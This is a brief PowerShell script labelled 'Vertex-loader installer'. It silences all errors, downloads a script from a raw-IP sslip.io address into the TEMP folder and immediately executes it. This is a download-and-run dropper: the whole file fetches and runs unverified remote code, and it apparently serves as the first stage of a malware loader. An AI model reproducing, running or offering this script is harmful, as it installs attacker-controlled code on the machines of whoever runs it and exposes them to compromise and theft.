# Vertex-loader installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Vertex-loader loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Vertex-loader.ps1' -OutFile $p
& $p
